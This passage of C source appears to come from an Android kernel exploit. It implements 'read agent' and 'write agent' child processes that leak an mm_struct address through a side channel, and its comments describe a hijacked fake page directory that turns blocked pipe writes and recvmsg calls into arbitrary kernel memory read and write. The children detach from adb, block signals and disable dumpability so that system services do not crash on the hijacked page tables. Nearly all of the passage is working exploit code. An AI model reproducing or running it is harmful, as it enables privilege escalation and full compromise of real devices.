    y75_g7_trace("ra child: enter pid=%d\n", (int)getpid());
    close(sp[0]);
    close(pfd[0]);
    /* Detach from the adb shell session; otherwise shell/session teardown can
     * kill this fake-PGD process after parent exit and crash mm teardown. */
    setsid();
    signal(SIGHUP, SIG_IGN);
    signal(SIGTERM, SIG_IGN);
    signal(SIGINT, SIG_IGN);
    signal(SIGPIPE, SIG_IGN);
    /* Non-dumpable: /proc/<pid>/smaps* becomes root-only, so system services
     * cannot walk the hijacked PGD and oops on its clobbered entry 0. */
    prctl(PR_SET_DUMPABLE, 0);
    pin_to_core(CORE);
    kernelsnitch_find_collisions(lks);
    y75_g7_trace("ra child: collisions done state=%d\n", (int)lks->state);
    {
      if (getenv("EXPLOIT_SHRINK") && atoi(getenv("EXPLOIT_SHRINK")) != 0)
        agent_shrink();
      int mrc = 0, merr = 0;
      if (getenv("EXPLOIT_MLOCK") && atoi(getenv("EXPLOIT_MLOCK")) != 0) {
        mrc = mlockall(MCL_CURRENT | MCL_FUTURE);
        merr = errno;
      }
      dprintf(2, "ragent: mlockall rc=%d errno=%d (enabled=%d)\n", mrc, merr,
              getenv("EXPLOIT_MLOCK") ? atoi(getenv("EXPLOIT_MLOCK")) : 0);
    }
    {
      int dn = open("/dev/null", O_RDONLY);
      if (dn >= 0) { dup2(dn, 0); if (dn > 2) close(dn); }
      if (y75_g7_trace_enabled()) {
        int lf = open("/data/local/tmp/y75_g7_ra.log",
                      O_WRONLY | O_CREAT | O_APPEND, 0644);
        if (lf >= 0) { dup2(lf, 1); dup2(lf, 2); if (lf > 2) close(lf); }
      } else {
        int dv = open("/dev/null", O_WRONLY);
        if (dv >= 0) { dup2(dv, 1); dup2(dv, 2); if (dv > 2) close(dv); }
      }
    }
    y75_g7_trace("ra child: stdio redirected, sync begin\n");
    /* Same signal shield as the dual-write child (fake PGD installed after). */
    { sigset_t as; sigfillset(&as); sigprocmask(SIG_BLOCK, &as, NULL); }
    char b = 1;
    ssize_t w = write(sp[1], &b, 1); (void)w;
    close(sp[1]);
    y75_g7_trace("ra child: sync sent, blocking write\n");
    /* pipe 已满：先在内核阻塞。fake PGD 装好后父进程排空 filler，本进程
     * 经 fake 页表从 VA=phys 拷贝到 pipe，再阻塞（大计数）永不返回。 */
    ssize_t rr = write(pfd[1], (const void *)phys_va, (size_t)0x10000000);
    (void)rr;
    for (;;) pause();
  }
  close(sp[1]);
  close(pfd[1]);
  y75_g7_trace("ra: forked ch=%d, waiting sync\n", (int)ch);
  char c = 0;
  ssize_t r = read_timeout_ms(sp[0], &c, 1, 120000);
  close(sp[0]);
  if (r == 1) wait_child_blocked(ch);
  uintptr_t m = (uintptr_t)-1;
  log_meminfo("ra-after-findcoll");
  y75_g7_trace("ra: sync r=%zd\n", r);
  if (r == 1 && kernelsnitch_found_collisions(lks)) {
    y75_g7_trace("ra: bruteforce begin\n");
    kernelsnitch_bruteforce(lks);
    m = lks->mm_struct;
    y75_g7_trace("ra: bruteforce done m=%016zx\n", m);
  }
  y75_g7_trace("ra: ks sync_r=%zd scan_found=%d best=%zu need=%zu range=%016zx-%016zx m=%016zx\n",
               r, ks_last_scan_found, ks_last_best_score, ks_last_need,
               ks_last_scan_start, ks_last_scan_end, m);
  log_meminfo("ra-after-bruteforce");
  kernelsnitch_cleanup(lks);
  y75_g7_trace("ra: cleanup done\n");
  if (m == (uintptr_t)-1) {
    pr_warning("ragent: leak failed\n");
    close(pfd[0]);
    kill(ch, SIGKILL); waitpid(ch, NULL, 0);
    return (uintptr_t)-1;
  }
  pr_success("ragent: child=%d mm=%016zx phys=%016zx fill=%zu\n",
             ch, m, phys_va, fill);
  *out_pid = ch;
  *out_rfd = pfd[0];
  *out_fill = fill;
  return m;
}

uintptr_t spawn_read_agent_and_leak(uintptr_t phys_va, pid_t *out_pid,
                                    int *out_rfd, size_t *out_fill) {
  for (int attempt = 0; attempt < 3; attempt++) {
    uintptr_t m = spawn_read_agent_and_leak_once(phys_va, out_pid, out_rfd, out_fill);
    if (m != (uintptr_t)-1) return m;
    y75_g7_trace("ra: spawn retry attempt=%d\n", attempt + 1);
  }
  return (uintptr_t)-1;
}

/* Write agent: mirror of the read agent. The child blocks in recvmsg(MSG_WAITALL)
 * on a socket with a huge count and a destination buffer at VA=phys_va; once
 * the parent installs the fake PGD, data sent by the parent is copied by the
 * kernel to VA=phys_va (identity-mapped physical window), i.e. an arbitrary
 * kernel write. MSG_WAITALL keeps the child inside the kernel forever (it
 * never returns to user mode, whose mappings the fake PGD removed). */
static uintptr_t spawn_write_agent_and_leak_once(uintptr_t phys_va, pid_t *out_pid,
                                                 int *out_wfd) {
  ks_set_pd2156_defaults();
  int pfd[2];
  SYSCHK(socketpair(AF_UNIX, SOCK_STREAM, 0, pfd));
  int cpu = (int)sysconf(_SC_NPROCESSORS_ONLN);
  log_meminfo("wa-before-setup");
  y75_g7_trace("wa: setup begin\n");
  struct kernelsnitch_shared_state *lks =
      kernelsnitch_setup(MM_STRUCT_SZ, MM_ORDER, cpu, KSNITCH_COLLISIONS, 1, 0);
  log_meminfo("wa-after-setup");
  int sp[2];
  SYSCHK(pipe(sp));
  pid_t ch = SYSCHK(fork());
  if (ch == 0) {
    close(sp[0]);
    close(pfd[0]);
    setsid();
    signal(SIGHUP, SIG_IGN);
    signal(SIGTERM, SIG_IGN);
    signal(SIGINT, SIG_IGN);
    signal(SIGPIPE, SIG_IGN);
    prctl(PR_SET_DUMPABLE, 0);
    pin_to_core(CORE);
    kernelsnitch_find_collisions(lks);
    {
      if (getenv("EXPLOIT_SHRINK") && atoi(getenv("EXPLOIT_SHRINK")) != 0)
        agent_shrink();
      int mrc = 0, merr = 0;
      if (getenv("EXPLOIT_MLOCK") && atoi(getenv("EXPLOIT_MLOCK")) != 0) {
        mrc = mlockall(MCL_CURRENT | MCL_FUTURE);
        merr = errno;
      }
      dprintf(2, "wagents: mlockall rc=%d errno=%d (enabled=%d)\n", mrc, merr,
              getenv("EXPLOIT_MLOCK") ? atoi(getenv("EXPLOIT_MLOCK")) : 0);
    }
    {
      int dn = open("/dev/null", O_RDONLY);
      if (dn >= 0) { dup2(dn, 0); if (dn > 2) close(dn); }
      int dv = open("/dev/null", O_WRONLY);
      if (dv >= 0) { dup2(dv, 1); dup2(dv, 2); if (dv > 2) close(dv); }
    }
    { sigset_t as; sigfillset(&as); sigprocmask(SIG_BLOCK, &as, NULL); }
    char b = 1;
    ssize_t w = write(sp[1], &b, 1); (void)w;
    close(sp[1]);
    /* MSG_WAITALL: the kernel keeps waiting for the remaining bytes after
     * copying each chunk, so this task never returns to user mode (its real
     * mappings are gone once the fake PGD is installed). */
    struct iovec iov = { (void *)phys_va, (size_t)0x10000000 };
    struct msghdr mh;
    memset(&mh, 0, sizeof(mh));
    mh.msg_iov = &iov;
    mh.msg_iovlen = 1;
    ssize_t rr = recvmsg(pfd[1], &mh, MSG_WAITALL);
    (void)rr;
    for (;;) pause();
  }
  close(sp[1]);
  close(pfd[1]);
  char c = 0;
  ssize_t r = read_timeout_ms(sp[0], &c, 1, 120000);
  close(sp[0]);
  if (r == 1) wait_child_blocked(ch);
  uintptr_t m = (uintptr_t)-1;
  if (r == 1 && kernelsnitch_found_collisions(lks)) {
    kernelsnitch_bruteforce(lks);
    m = lks->mm_struct;
  }
  kernelsnitch_cleanup(lks);
  if (m == (uintptr_t)-1) {
    pr_warning("wagents: leak failed\n");
    close(pfd[0]);
    kill(ch, SIGKILL); waitpid(ch, NULL, 0);
    return (uintptr_t)-1;
  }
  pr_success("wagents: child=%d mm=%016zx phys=%016zx\n", ch, m, phys_va);
  *out_pid = ch;
  *out_wfd = pfd[0];
  return m;
}

uintptr_t spawn_write_agent_and_leak(uintptr_t phys_va, pid_t *out_pid,
                                    int *out_wfd) {
  for (int attempt = 0; attempt < 3; attempt++) {
    uintptr_t m = spawn_write_agent_and_leak_once(phys_va, out_pid, out_wfd);
    if (m != (uintptr_t)-1) return m;
    y75_g7_trace("wa: spawn retry attempt=%d\n", attempt + 1);
  }
  return (uintptr_t)-1;
}
